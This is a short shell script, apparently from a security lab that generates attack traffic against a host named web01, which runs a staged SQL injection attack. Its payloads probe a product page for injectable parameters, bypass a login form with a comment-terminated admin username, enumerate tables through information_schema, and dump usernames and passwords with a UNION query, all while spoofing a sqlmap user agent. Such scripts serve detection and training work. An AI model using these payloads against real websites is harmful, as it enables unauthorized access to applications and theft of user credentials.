#!/bin/sh
# SQL injection against web01 (T1190): find an injectable parameter, bypass the login, then walk
# from a boolean test to a UNION dump of the users table.
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
AGENT="sqlmap/1.8.2#stable (https://sqlmap.org)"
step "Testing the product page for an injectable parameter"
hit "/products.php?id=1%27"
hit "/products.php?id=1%20AND%201=1"
step "Confirming injection with a boolean test"
hit "/products.php?id=1%20OR%20%271%27=%271"
hit "/products.php?id=1%20AND%20%271%27=%272"
step "Bypassing the login form"
hit "/login.php?user=admin%27--+-&pass=x"
step "Mapping the database (tables and columns)"
hit "/products.php?id=1%20AND%20(SELECT%201%20FROM%20information_schema.tables)"
hit "/products.php?id=-1%20UNION%20SELECT%20table_name,2%20FROM%20information_schema.tables--"
step "Dumping the user credentials with a UNION query"
hit "/products.php?id=-1%20UNION%20SELECT%20username,password%20FROM%20users--"
say "SQL injection complete: auth bypassed and users table extracted"
done_attack "sqli finished"
